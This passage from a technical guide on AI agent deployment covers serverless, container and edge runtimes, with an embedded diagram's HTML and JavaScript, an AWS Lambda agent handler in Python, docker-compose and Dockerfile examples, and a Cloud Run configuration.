    :root[data-theme="dark"] .dd-zone { fill: rgba(245,245,245,0.03); stroke: rgba(245,245,245,0.14); }
    :root[data-theme="dark"] .dd-box-focal { fill: rgba(240,138,89,0.12); stroke: #f08a59; }
    :root[data-theme="dark"] .dd-box-backend { fill: #393e53; stroke: #f5f5f5; }
    :root[data-theme="dark"] .dd-box-store { fill: rgba(245,245,245,0.06); stroke: #bfc0c0; }
    :root[data-theme="dark"] .dd-box-external { fill: rgba(245,245,245,0.04); stroke: rgba(245,245,245,0.32); }
    :root[data-theme="dark"] .dd-box-input { fill: rgba(191,192,192,0.10); stroke: #949eb2; }
    :root[data-theme="dark"] .dd-box-optional { fill: rgba(245,245,245,0.03); stroke: rgba(245,245,245,0.26); }
    :root[data-theme="dark"] .dd-box-security { fill: rgba(240,138,89,0.07); stroke: rgba(240,138,89,0.60); }
    :root[data-theme="dark"] .dd-tag-focal { stroke: rgba(240,138,89,0.55); }
    :root[data-theme="dark"] .dd-tag-ink { stroke: rgba(245,245,245,0.38); }
    :root[data-theme="dark"] .dd-tag-muted { stroke: rgba(191,192,192,0.45); }
    :root[data-theme="dark"] .dd-tag-soft { stroke: rgba(148,158,178,0.45); }
    :root[data-theme="dark"] .dd-txt-ink { fill: #f5f5f5; }
    :root[data-theme="dark"] .dd-txt-muted { fill: #bfc0c0; }
    :root[data-theme="dark"] .dd-txt-soft { fill: #949eb2; }
    :root[data-theme="dark"] .dd-txt-accent { fill: #f08a59; }
    :root[data-theme="dark"] .dd-txt-link { fill: #739fdf; }
    :root[data-theme="dark"] .dd-wm-ink { fill: rgba(245,245,245,0.06); }
    :root[data-theme="dark"] .dd-wm-accent { fill: rgba(240,138,89,0.10); }
    :root[data-theme="dark"] .dd-line-muted { stroke: #bfc0c0; }
    :root[data-theme="dark"] .dd-line-soft { stroke: rgba(245,245,245,0.22); }
    :root[data-theme="dark"] .dd-line-accent { stroke: #f08a59; }
    :root[data-theme="dark"] .dd-line-link { stroke: #739fdf; }
    :root[data-theme="dark"] .dd-rule { stroke: rgba(245,245,245,0.12); }
    :root[data-theme="dark"] .dd-marker-muted { fill: #bfc0c0; }
    :root[data-theme="dark"] .dd-marker-accent { fill: #f08a59; }
    :root[data-theme="dark"] .dd-marker-link { fill: #739fdf; }
    :root[data-theme="dark"] .dd-marker-open { stroke: #bfc0c0; }
    :root[data-theme="dark"] .dd-hollow-tri { fill: #2d3142; stroke: #f5f5f5; }
    :root[data-theme="dark"] .dd-filled-dia { fill: #f5f5f5; stroke: #f5f5f5; }

    body {
      margin: 0;
      padding: 20px 24px 18px;
      color: var(--color-ink);
      background: var(--color-paper);
      font-family: var(--font-sans);
    }
    [data-motion-root] {
      width: 100%;
      max-width: 1444px;
      min-width: 0;
      margin: 0 auto;
    }
    .eyebrow {
      margin: 0 0 6px;
      color: var(--color-muted);
      font: 500 11px/1.4 var(--font-mono); letter-spacing: 0.18em; text-transform: uppercase;
    }
    h1 {
      margin: 0 0 16px;
      font-family: var(--font-serif);
      font-size: clamp(1.35rem, 2vw + 0.6rem, 1.75rem);
      font-weight: 400;
      letter-spacing: -0.02em;
      line-height: 1.18;
      color: var(--color-ink);
    }
    .diagram-container { width: 100%; overflow-x: auto; }
    svg { display: block; width: 100%; min-width: 1444px; }

    .motion-ready [data-motion-item] {
      opacity: .14;
      transform: translateY(6px);
      transform-box: fill-box;
      transform-origin: center;
      transition: opacity var(--motion-step) var(--motion-ease),
                  transform var(--motion-step) var(--motion-ease);
    }
    .motion-ready [data-motion-item].is-visible,
    .motion-ready[data-frame="end"] [data-motion-item],
    .motion-ready[data-frame="static"] [data-motion-item] {
      opacity: 1;
      transform: none;
    }
    .draw-path {
      fill: none;
      stroke: var(--color-accent);
      stroke-width: 2.4;
      stroke-dasharray: 1;
      stroke-dashoffset: 1;
      pointer-events: none;
    }
    .motion-ready .draw-path.is-visible {
      animation: draw-path var(--motion-step) linear forwards;
    }
    @keyframes draw-path { to { stroke-dashoffset: 0; } }

    [data-motion-controls] {
      display: none;
      align-items: center;
      flex-wrap: wrap;
      gap: 6px;
      margin-top: 12px;
      padding-top: 10px;
      border-top: 1px solid var(--color-rule);
    }
    .motion-ready [data-motion-controls] { display: flex; }
    [data-motion-controls][hidden] { display: none !important; }
    [data-motion-controls] button {
      min-width: 44px;
      min-height: 44px;
      padding: 6px 11px;
      border: 1px solid var(--color-rule-solid);
      border-radius: 4px;
      color: var(--color-ink);
      background: var(--color-card);
      font: 600 11.5px/1 var(--font-sans);
      cursor: pointer;
    }
    [data-motion-controls] button:hover { border-color: var(--color-accent); }
    [data-motion-controls] button:focus-visible {
      outline: 2px solid var(--color-accent);
      outline-offset: 2px;
    }
    [data-motion-controls] button:disabled { cursor: not-allowed; opacity: .42; }
    .keyboard-help {
      color: var(--color-soft);
      font: 400 10.5px/1.4 var(--font-mono);
      margin-left: 4px;
    }
    [data-motion-status-visible] {
      margin-left: auto;
      color: var(--color-muted);
      font: 500 11px/1.4 var(--font-mono);
    }
    .sr-only {
      position: absolute;
      width: 1px;
      height: 1px;
      padding: 0;
      margin: -1px;
      overflow: hidden;
      clip: rect(0,0,0,0);
      white-space: nowrap;
      border: 0;
    }
    noscript p {
      margin: 10px 0 0;
      color: var(--color-muted);
      font: 500 11px/1.4 var(--font-mono);
    }
    html[data-motion="static"] [data-motion-controls],
    html[data-motion="static"] [data-motion-decorative] { display: none !important; }
    html[data-motion="static"] [data-motion-item] {
      opacity: 1 !important;
      transform: none !important;
      animation: none !important;
      transition: none !important;
    }
    html[data-motion="step"] [data-motion-controls],
    html[data-motion="step"] [data-motion-decorative] { display: none !important; }
    html[data-motion="step"] [data-motion-item] {
      animation: none !important;
      transition: none !important;
    }
    @media (prefers-reduced-motion: reduce) {
      *, *::before, *::after {
        animation-duration: .001ms !important;
        animation-iteration-count: 1 !important;
        scroll-behavior: auto !important;
        transition-duration: .001ms !important;
      }
      [data-motion-item] { opacity: 1 !important; transform: none !important; }
      [data-motion-decorative] { display: none !important; }
      [data-motion-controls] { display: none !important; }
    }
    @media print {
      :root {
        color-scheme: light;
        --color-paper: #f5f5f5;
        --color-ink: #2d3142;
        --color-muted: #4f5d75;
      }
      .diagram-container { overflow-x: visible; }
      svg { min-width: 0; }
      [data-motion-controls], [data-motion-decorative] { display: none !important; }
      [data-motion-item] {
        opacity: 1 !important;
        transform: none !important;
        animation: none !important;
        transition: none !important;
      }
    }
  </style>
</head>
<body>
  <main data-motion-root data-motion-mode="reveal" data-step-count="4" data-step-current="4" data-frame="static" data-static-frame="complete">
    <p class="eyebrow">Architecture · Ai Agents</p>
    <h1>The Spectrum of Runtime Options</h1>
    <div class="diagram-container">
      <svg viewBox="0 0 1444 416" xmlns="http://www.w3.org/2000/svg" role="img" aria-labelledby="10-agent-infrastructure-1-1-title 10-agent-infrastructure-1-1-desc">
        <title id="10-agent-infrastructure-1-1-title">The Spectrum of Runtime Options</title>
        <desc id="10-agent-infrastructure-1-1-desc">Architecture diagram for The Spectrum of Runtime Options illustrating relationships across Serverless Functions (Lambda) - Simple agents, &lt;15min tasks - Cold start: 1-10s - Cost: Per invocation, Container Tasks (ECS / Cl</desc>
        <defs>
          <pattern id="10-agent-infrastructure-1-1-dots" width="22" height="22" patternUnits="userSpaceOnUse">
            <circle class="dd-dot" cx="1" cy="1" r="0.9" fill="rgba(45,49,66,0.10)"/>
          </pattern>
          <marker id="10-agent-infrastructure-1-1-arrow" markerWidth="8" markerHeight="6" refX="7" refY="3" orient="auto">
            <polygon class="dd-marker-muted" points="0 0, 8 3, 0 6" fill="#4f5d75"/>
          </marker>
          <marker id="10-agent-infrastructure-1-1-arrow-accent" markerWidth="8" markerHeight="6" refX="7" refY="3" orient="auto">
            <polygon class="dd-marker-accent" points="0 0, 8 3, 0 6" fill="#bf4520"/>
          </marker>
          <marker id="10-agent-infrastructure-1-1-arrow-link" markerWidth="8" markerHeight="6" refX="7" refY="3" orient="auto">
            <polygon class="dd-marker-link" points="0 0, 8 3, 0 6" fill="#2e5aa8"/>
          </marker>
          <marker id="10-agent-infrastructure-1-1-arrow-open" markerWidth="8" markerHeight="6" refX="7" refY="3" orient="auto">
            <polyline class="dd-marker-open" points="0 0, 8 3, 0 6" fill="none" stroke="#4f5d75" stroke-width="1.2"/>
          </marker>
        </defs>
        <rect class="dd-bg" width="100%" height="100%" fill="#f5f5f5"/>
        <rect width="100%" height="100%" fill="url(#10-agent-infrastructure-1-1-dots)" opacity="0.55"/>
        <rect class="dd-zone" x="56" y="100" width="1348" height="144" rx="8" fill="rgba(45,49,66,0.02)" stroke="rgba(45,49,66,0.12)" stroke-width="0.8" stroke-dasharray="5,4"/>
        <rect class="dd-mask" x="68" y="104" width="132" height="12" rx="2" fill="#f5f5f5"/>
        <text class="dd-txt-soft" x="134" y="113" fill="#5a6580" font-size="7" font-weight="500" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.14em">AGENT COMPUTE SPECTRU…</text>
        <path class="dd-line-accent" d="M 304,178 H 340 V 182 H 436" fill="none" stroke="#bf4520" stroke-width="1.4" marker-end="url(#10-agent-infrastructure-1-1-arrow-accent)"/>
        <path class="dd-line-muted" d="M 668,174 H 698 Q 704,174 704,180 V 180 Q 704,186 710,186 H 800" fill="none" stroke="#4f5d75" stroke-width="1.2" marker-end="url(#10-agent-infrastructure-1-1-arrow)"/>
        <path class="dd-line-muted" d="M 1032,170 H 1060 Q 1068,170 1068,178 V 182 Q 1068,190 1076,190 H 1164" fill="none" stroke="#4f5d75" stroke-width="1.2" marker-end="url(#10-agent-infrastructure-1-1-arrow)"/>
        <path data-motion-item data-step="2" data-motion-decorative aria-hidden="true" focusable="false" pathLength="1" class="draw-path" d="M 304,178 H 340 V 182 H 436"/>
        <g data-motion-item data-step="1" aria-label="Stage 1: Serverless Functions (Lambda)">
          <rect class="dd-mask" x="72" y="128" width="232" height="100" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-backend" x="72" y="128" width="232" height="100" rx="6" fill="#ffffff" stroke="#2d3142" stroke-width="1"/>
          <rect class="dd-tag-ink" x="80" y="134" width="28" height="12" rx="2" fill="transparent" stroke="rgba(45,49,66,0.38)" stroke-width="0.8"/>
          <text class="dd-txt-ink" x="94" y="143" fill="#2d3142" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">AI</text>
          <text class="dd-txt-ink" x="188" y="167" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">Serverless Functions</text>
          <text class="dd-txt-ink" x="188" y="182" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">(Lambda)</text>
          <text class="dd-txt-muted" x="188" y="200" fill="#4f5d75" font-size="9" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle">- Simple agents, &lt;15min tasks · -</text>
          <text class="dd-txt-muted" x="188" y="213" fill="#4f5d75" font-size="9" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle">Cold start: 1-10s · - Cost: Per invo…</text>
        </g>
        <g data-motion-item data-step="2" aria-label="Stage 2: Container Tasks (ECS / Cloud Run)">
          <rect class="dd-mask" x="436" y="128" width="232" height="100" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-focal" x="436" y="128" width="232" height="100" rx="6" fill="rgba(191,69,32,0.08)" stroke="#bf4520" stroke-width="1"/>
          <rect class="dd-tag-focal" x="444" y="134" width="28" height="12" rx="2" fill="transparent" stroke="rgba(191,69,32,0.50)" stroke-width="0.8"/>
          <text class="dd-txt-accent" x="458" y="143" fill="#bf4520" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">AI</text>
          <text class="dd-txt-ink" x="552" y="167" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">Container Tasks (ECS / Cloud</text>
          <text class="dd-txt-ink" x="552" y="182" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">Run)</text>
          <text class="dd-txt-muted" x="552" y="200" fill="#4f5d75" font-size="9" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle">- Batch agents, variable load · -</text>
          <text class="dd-txt-muted" x="552" y="213" fill="#4f5d75" font-size="9" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle">Startup: 5-30s · - Cost: Per second</text>
          <text class="dd-wm-accent" x="660" y="222" fill="rgba(191,69,32,0.08)" font-size="28" font-weight="600" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="end">01</text>
        </g>
        <g data-motion-item data-step="3" aria-label="Stage 3: Long-Running Services (K8s)">
          <rect class="dd-mask" x="800" y="136" width="232" height="84" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-backend" x="800" y="136" width="232" height="84" rx="6" fill="#ffffff" stroke="#2d3142" stroke-width="1"/>
          <rect class="dd-tag-ink" x="808" y="142" width="36" height="12" rx="2" fill="transparent" stroke="rgba(45,49,66,0.38)" stroke-width="0.8"/>
          <text class="dd-txt-ink" x="826" y="151" fill="#2d3142" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">QUEUE</text>
          <text class="dd-txt-ink" x="916" y="175" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">Long-Running Services (K8s)</text>
          <text class="dd-txt-muted" x="916" y="193" fill="#4f5d75" font-size="9" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle">- Streaming, WebSockets, high traffic</text>
          <text class="dd-txt-muted" x="916" y="206" fill="#4f5d75" font-size="9" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle">· - Always warm (0ms) · - Cost: Per…</text>
        </g>
        <g data-motion-item data-step="4" aria-label="Stage 4: Dedicated VMs / Bare Metal">
          <rect class="dd-mask" x="1164" y="136" width="224" height="84" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-backend" x="1164" y="136" width="224" height="84" rx="6" fill="#ffffff" stroke="#2d3142" stroke-width="1"/>
          <rect class="dd-tag-ink" x="1172" y="142" width="28" height="12" rx="2" fill="transparent" stroke="rgba(45,49,66,0.38)" stroke-width="0.8"/>
          <text class="dd-txt-ink" x="1186" y="151" fill="#2d3142" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">SVC</text>
          <text class="dd-txt-ink" x="1276" y="175" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">Dedicated VMs / Bare Metal</text>
          <text class="dd-txt-muted" x="1276" y="193" fill="#4f5d75" font-size="9" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle">- Self-hosted GPU inference, full</text>
          <text class="dd-txt-muted" x="1276" y="206" fill="#4f5d75" font-size="9" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle">control · - Always warm (0ms)…</text>
        </g>
        <line class="dd-rule" x1="40" y1="364" x2="1404" y2="364" stroke="rgba(45,49,66,0.10)" stroke-width="0.8"/>
        <text class="dd-txt-muted" x="40" y="380" fill="#4f5d75" font-size="8" font-family="'Geist Mono', ui-monospace, monospace" letter-spacing="0.16em">LEGEND</text>
        <rect class="dd-box-backend" x="40" y="392" width="14" height="10" rx="2" fill="#ffffff" stroke="#2d3142" stroke-width="1"/>
        <text class="dd-txt-muted" x="60" y="400" fill="#4f5d75" font-size="8.5" font-family="'Geist', system-ui, sans-serif">Service / step</text>
        <rect class="dd-box-focal" x="155" y="392" width="14" height="10" rx="2" fill="rgba(191,69,32,0.08)" stroke="#bf4520" stroke-width="1"/>
        <text class="dd-txt-muted" x="175" y="400" fill="#4f5d75" font-size="8.5" font-family="'Geist', system-ui, sans-serif">Focal / primary</text>
      </svg>
    </div>
    <div data-motion-controls role="group" aria-label="Diagram playback controls">
      <button type="button" data-motion-action="prev">Previous</button>
      <button type="button" data-motion-action="play" aria-pressed="false">Play</button>
      <button type="button" data-motion-action="pause" aria-pressed="true">Pause</button>
      <button type="button" data-motion-action="next">Next</button>
      <button type="button" data-motion-action="replay">Replay</button>
      <span class="keyboard-help">←/→ step · Space play/pause · R replay</span>
      <span data-motion-status-visible aria-hidden="true">Step <span data-motion-step-label>4</span> of 4</span>
    </div>
    <p class="sr-only" data-motion-status role="status" aria-live="polite" aria-atomic="true"></p>
    <noscript><p>Animation controls require JavaScript. The complete final diagram is shown above.</p></noscript>
  </main>
  <script data-diagram-controls>
    (() => {
      const params = new URLSearchParams(location.search);
      const staticOverride = params.get('motion') === 'static' || document.documentElement.dataset.motion === 'static';
      const requestedStep = params.get('step');
      const reduce = matchMedia('(prefers-reduced-motion: reduce)');
      document.fonts.ready.then(() => { document.documentElement.dataset.fontsReady = 'true'; });

      document.querySelectorAll('[data-motion-root]').forEach((root) => {
        const count = Number(root.dataset.stepCount);
        const hold = parseFloat(getComputedStyle(root).getPropertyValue('--motion-hold')) || 720;
        const parsedStep = requestedStep !== null && /^\d+$/.test(requestedStep) ? Number(requestedStep) : null;
        const exactStep = params.get('motion') === 'step' && Number.isSafeInteger(parsedStep) && parsedStep >= 0 && parsedStep <= count ? parsedStep : null;
        const items = [...root.querySelectorAll('[data-motion-item]')];
        const labels = Array.from({ length: count + 1 }, (_, index) => index === 0
          ? 'Ready'
          : items.filter((item) => !item.hasAttribute('data-motion-decorative') && Number(item.dataset.step) === index)
              .map((item) => item.getAttribute('aria-label')).join('; '));
        const controls = root.querySelector('[data-motion-controls]');
        const status = root.querySelector('[data-motion-status]');
        const visibleStep = root.querySelector('[data-motion-step-label]');
        let step = count;
        let timer = 0;
        let playing = false;
        let stepBeforeReduce = 0;
        let resumeAfterReduce = root.dataset.motionMode === 'reveal';

        const buttons = (action) => controls.querySelector(`[data-motion-action="${action}"]`);
        const clearClock = () => { window.clearTimeout(timer); timer = 0; };
        const announce = () => { status.textContent = `Step ${step} of ${count}: ${labels[step] || 'Complete'}`; };
        const setControlsAvailable = (available) => {
          controls.hidden = !available;
          controls.setAttribute('aria-hidden', String(!available));
          controls.dataset.playbackDisabled = String(!available);
          controls.querySelectorAll('button').forEach((control) => { control.disabled = !available; });
        };

        function render(next, userInitiated = false) {
          step = Math.max(0, Math.min(count, next));
          root.dataset.stepCurrent = String(step);
          root.dataset.frame = step === count ? 'end' : step === 0 ? 'start' : 'step';
          items.forEach((item) => {
            const itemStep = Number(item.dataset.step);
            item.classList.toggle('is-visible', itemStep <= step);
            item.classList.toggle('is-current', itemStep === step);
          });
          if (visibleStep) visibleStep.textContent = String(step);
          const unavailable = controls.dataset.playbackDisabled === 'true';
          buttons('prev').disabled = unavailable || step === 0;
          buttons('next').disabled = unavailable || step === count;
          if (userInitiated) announce();
        }

        function pause(userInitiated = false) {
          clearClock();
          playing = false;
          root.classList.remove('is-playing');
          buttons('play').setAttribute('aria-pressed', 'false');
          buttons('pause').setAttribute('aria-pressed', 'true');
          if (userInitiated) status.textContent = `Paused at step ${step} of ${count}`;
        }

        function finish() {
          pause(false);
          root.dataset.frame = 'end';
          status.textContent = `Complete · step ${count} of ${count}`;
        }

        function tick() {
          if (!playing) return;
          if (step >= count) { finish(); return; }
          render(step + 1, false);
          if (step >= count) { finish(); return; }
          timer = window.setTimeout(tick, hold);
        }

        function play(fromStart = false, userInitiated = false) {
          clearClock();
          if (fromStart || step >= count) render(0, userInitiated);
          playing = true;
          root.classList.add('is-playing');
          buttons('play').setAttribute('aria-pressed', 'true');
          buttons('pause').setAttribute('aria-pressed', 'false');
          timer = window.setTimeout(tick, hold);
        }

        controls.addEventListener('click', (event) => {
          const button = event.target.closest('[data-motion-action]');
          if (!button) return;
          const action = button.dataset.motionAction;
          if (action === 'play') play(false, true);
          if (action === 'pause') pause(true);
          if (action === 'replay') play(true, true);
          if (action === 'prev') { pause(false); render(step - 1, true); }
          if (action === 'next') { pause(false); render(step + 1, true); }
        });

        root.addEventListener('keydown', (event) => {
          if (event.target.matches('input, textarea, select, a[href]')) return;
          const keys = { ArrowLeft: step - 1, ArrowRight: step + 1, Home: 0, End: count };
          if (event.code === 'Space' && !event.target.closest('button')) {
            event.preventDefault();
            playing ? pause(true) : play(false, true);
            return;
          }
          if (!event.ctrlKey && !event.metaKey && !event.altKey && event.key.toLowerCase() === 'r') {
            event.preventDefault();
            play(true, true);
            return;
          }
          if (!(event.key in keys)) return;
          event.preventDefault();
          pause(false);
          render(keys[event.key], true);
        });

        document.addEventListener('visibilitychange', () => {
          if (document.visibilityState === 'hidden' && playing) pause(false);
        });
        reduce.addEventListener('change', (event) => {
          if (event.matches && root.dataset.motionState !== 'reduced') {
            stepBeforeReduce = step;
            resumeAfterReduce = playing;
          }
          pause(false);
          if (event.matches) {
            setControlsAvailable(false);
            render(count, false);
            root.dataset.frame = 'static';
            root.dataset.motionState = 'reduced';
            status.textContent = 'Reduced motion · complete static frame · playback controls unavailable';
          } else if (staticOverride || root.dataset.motionMode === 'none') {
            setControlsAvailable(false);
            render(count, false);
            root.dataset.frame = 'static';
            root.dataset.motionState = 'static';
            status.textContent = 'Static frame · complete diagram · playback controls unavailable';
          } else {
            delete root.dataset.motionState;
            if (exactStep !== null) {
              setControlsAvailable(false);
              render(exactStep, false);
              root.dataset.frame = 'step';
              root.dataset.motionState = 'test';
              status.textContent = `Test frame · step ${step} of ${count} · playback controls unavailable`;
            } else {
              setControlsAvailable(true);
              render(stepBeforeReduce, false);
              status.textContent = `Ready · step ${step} of ${count}`;
              if (resumeAfterReduce && root.dataset.motionMode === 'reveal') {
                play(false, false);
              }
            }
            resumeAfterReduce = false;
          }
        });

        if (staticOverride) {
          document.documentElement.dataset.motion = 'static';
          pause(false);
          setControlsAvailable(false);
          render(count, false);
          root.dataset.frame = 'static';
          root.dataset.motionState = 'static';
          status.textContent = 'Static frame · complete diagram · playback controls unavailable';
        } else if (reduce.matches || root.dataset.motionMode === 'none') {
          pause(false);
          setControlsAvailable(false);
          render(count, false);
          root.dataset.frame = 'static';
          root.dataset.motionState = reduce.matches ? 'reduced' : 'static';
          status.textContent = reduce.matches
            ? 'Reduced motion · complete static frame · playback controls unavailable'
            : 'Static frame · complete diagram · playback controls unavailable';
        } else if (exactStep !== null) {
          document.documentElement.dataset.motion = 'step';
          pause(false);
          setControlsAvailable(false);
          render(exactStep, false);
          root.dataset.frame = 'step';
          root.dataset.motionState = 'test';
          status.textContent = `Test frame · step ${step} of ${count} · playback controls unavailable`;
        } else if (root.dataset.motionMode === 'reveal') {
          setControlsAvailable(true);
          render(0, false);
          play(false, false);
        } else {
          pause(false);
          setControlsAvailable(true);
          render(0, false);
          status.textContent = `Ready · step 0 of ${count}`;
        }
        root.classList.add('motion-ready');
      });
    })();
  </script>
</body>
</html>
```

### Serverless Agents (AWS Lambda, Vercel Functions, Cloudflare Workers)

**When it works:** Simple agents with few tool calls, low-to-moderate traffic, request-response pattern.

**When it breaks:** Long-running agents (Lambda: 15min max), streaming responses, agents needing persistent connections.

```python
# AWS Lambda agent handler
import json
import boto3
from anthropic import Anthropic

client = Anthropic()

def lambda_handler(event, context):
    """Serverless agent -- works for simple, short-lived tasks."""
    body = json.loads(event["body"])
    user_message = body["message"]
    conversation_id = body.get("conversation_id")

    # Load state from DynamoDB (stateless function needs external state)
    messages = load_conversation(conversation_id) if conversation_id else []
    messages.append({"role": "user", "content": user_message})

    tools = [
        {
            "name": "search_docs",
            "description": "Search documentation",
            "input_schema": {
                "type": "object",
                "properties": {
                    "query": {"type": "string"}
                },
                "required": ["query"]
            }
        }
    ]

    # Agent loop -- must complete within Lambda timeout
    max_iterations = 5
    for _ in range(max_iterations):
        response = client.messages.create(
            model="claude-sonnet-4-20250514",
            max_tokens=4096,
            tools=tools,
            messages=messages
        )

        messages.append({"role": "assistant", "content": response.content})

        if response.stop_reason == "end_turn":
            break

        if response.stop_reason == "tool_use":
            tool_results = execute_tools(response.content)
            messages.append({"role": "user", "content": tool_results})

    # Persist state back to DynamoDB
    save_conversation(conversation_id, messages)

    return {
        "statusCode": 200,
        "body": json.dumps({
            "response": extract_text(response.content),
            "conversation_id": conversation_id
        })
    }
```

**Serverless limitations and workarounds:**

| Limitation                 | Workaround                                                        |
| -------------------------- | ----------------------------------------------------------------- |
| 15-minute timeout (Lambda) | Break into step functions, use SQS for continuation               |
| No WebSocket/streaming     | Use API Gateway WebSocket API or return presigned URL for polling |
| Cold starts (1-10s)        | Provisioned concurrency, keep-warm pings                          |
| No persistent connections  | External state store (DynamoDB, Redis)                            |
| Memory limits (10GB max)   | Offload to S3, use EFS mount                                      |

### Container-Based Agents (ECS, Cloud Run, Fly.io)

**The sweet spot for most production agents.** Containers give you isolation, reproducibility, and enough flexibility for long-running tasks without the operational burden of managing servers.

```yaml
# docker-compose.yml for agent service
version: '3.8'

services:
  agent-service:
    build:
      context: .
      dockerfile: Dockerfile
    environment:
      - ANTHROPIC_API_KEY=${ANTHROPIC_API_KEY}
      - REDIS_URL=redis://redis:6379
      - DATABASE_URL=postgresql://db:5432/agents
    ports:
      - '8080:8080'
    deploy:
      resources:
        limits:
          memory: 2G
          cpus: '1.0'
      replicas: 3
    healthcheck:
      test: ['CMD', 'curl', '-f', 'http://localhost:8080/health']
      interval: 30s
      timeout: 10s
      retries: 3

  redis:
    image: redis:7-alpine
    volumes:
      - redis-data:/data

  db:
    image: postgres:16-alpine
    environment:
      POSTGRES_DB: agents
      POSTGRES_PASSWORD: ${DB_PASSWORD}
    volumes:
      - pg-data:/var/lib/postgresql/data

volumes:
  redis-data:
  pg-data:
```

```dockerfile
# Dockerfile for agent service
FROM python:3.12-slim AS base

WORKDIR /app

# Install dependencies in a separate layer for caching
COPY requirements.txt .
RUN pip install --no-cache-dir -r requirements.txt

# Copy application code
COPY src/ ./src/

# Non-root user for security
RUN useradd --create-home appuser
USER appuser

EXPOSE 8080

CMD ["uvicorn", "src.main:app", "--host", "0.0.0.0", "--port", "8080"]
```

**Google Cloud Run configuration:**

```yaml
# cloud-run-service.yaml
apiVersion: serving.knative.dev/v1
kind: Service
metadata:
  name: agent-service
spec:
  template:
    metadata:
      annotations:
        autoscaling.knative.dev/minScale: '1' # Avoid cold starts
        autoscaling.knative.dev/maxScale: '100'
        run.googleapis.com/cpu-throttling: 'false' # Full CPU always
        run.googleapis.com/execution-environment: gen2
    spec:
      containerConcurrency: 10 # Agents are I/O bound, can share CPU
      timeoutSeconds: 900 # 15-minute timeout for long agents
      containers:
        - image: gcr.io/my-project/agent-service:latest
          resources:
            limits:
              memory: '2Gi'
              cpu: '2'
          ports:
            - containerPort: 8080
          env:
            - name: ANTHROPIC_API_KEY
              valueFrom:
                secretKeyRef:
                  name: anthropic-key
                  key: latest
```

### Edge Deployment

Edge deployment places agents closer to users geographically. Useful for latency-sensitive applications, but limited by edge runtime constraints.

```html preview title="Edge Deployment"
<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <title>Edge Deployment</title>
  <link href="https://fonts.googleapis.com/css2?family=Instrument+Serif:ital@0;1&family=Geist:wght@400;500;600&family=Geist+Mono:wght@400;500;600&family=Noto+Serif:ital@0;1&family=Noto+Sans+KR:wght@400;500;600&family=Noto+Serif+KR:wght@400&family=Noto+Sans+TC:wght@400;500;600&family=Noto+Serif+TC:wght@400&display=swap" rel="stylesheet">
  <style>
    *, *::before, *::after { box-sizing: border-box; }
    :root {
      color-scheme: light;
      --color-paper: #f5f5f5;
      --color-paper-2: #ececec;
      --color-card: #ffffff;
      --color-ink: #2d3142;
      --color-muted: #4f5d75;
      --color-soft: #5a6580;
      --color-rule: rgba(45,49,66,0.12);
      --color-rule-solid: #bfc0c0;
      --color-accent: #bf4520;
      --color-accent-tint: rgba(191,69,32,0.08);
      --color-link: #2e5aa8;
      --font-sans: 'Geist', system-ui, sans-serif;
      --font-sans-cjk: 'Geist', 'PingFang SC', 'Noto Sans SC', 'Noto Sans TC', 'Microsoft YaHei', sans-serif;
      --font-serif: 'Instrument Serif', 'Noto Serif', 'Noto Serif KR', 'Noto Serif TC', 'PingFang SC', serif;
      --font-mono: 'Geist Mono', ui-monospace, monospace;
      --motion-fast: 160ms;
      --motion-step: 420ms;
      --motion-hold: 560ms;
      --motion-total: 1680ms;
      --motion-ease: cubic-bezier(.2,.8,.2,1);
    }
    :root[data-theme="dark"] {
      color-scheme: dark;
      --color-paper: #2d3142;
      --color-paper-2: #393e53;
      --color-card: #393e53;
      --color-ink: #f5f5f5;
      --color-muted: #bfc0c0;
      --color-soft: #949eb2;
      --color-rule: rgba(245,245,245,0.12);
      --color-rule-solid: rgba(191,192,192,0.25);
      --color-accent: #f08a59;
      --color-accent-tint: rgba(240,138,89,0.12);
      --color-link: #739fdf;
    }
    @media (prefers-color-scheme: dark) {
      :root:not([data-theme="light"]) {
        color-scheme: dark;
        --color-paper: #2d3142;
        --color-paper-2: #393e53;
        --color-card: #393e53;
        --color-ink: #f5f5f5;
        --color-muted: #bfc0c0;
        --color-soft: #949eb2;
        --color-rule: rgba(245,245,245,0.12);
        --color-rule-solid: rgba(191,192,192,0.25);
        --color-accent: #f08a59;
        --color-accent-tint: rgba(240,138,89,0.12);
        --color-link: #739fdf;
      }
    }
    :root[data-theme="dark"] .dd-bg,
    :root[data-theme="dark"] .dd-mask { fill: #2d3142; }
    :root[data-theme="dark"] .dd-dot { fill: rgba(245,245,245,0.10); }
    :root[data-theme="dark"] .dd-zone { fill: rgba(245,245,245,0.03); stroke: rgba(245,245,245,0.14); }
    :root[data-theme="dark"] .dd-box-focal { fill: rgba(240,138,89,0.12); stroke: #f08a59; }
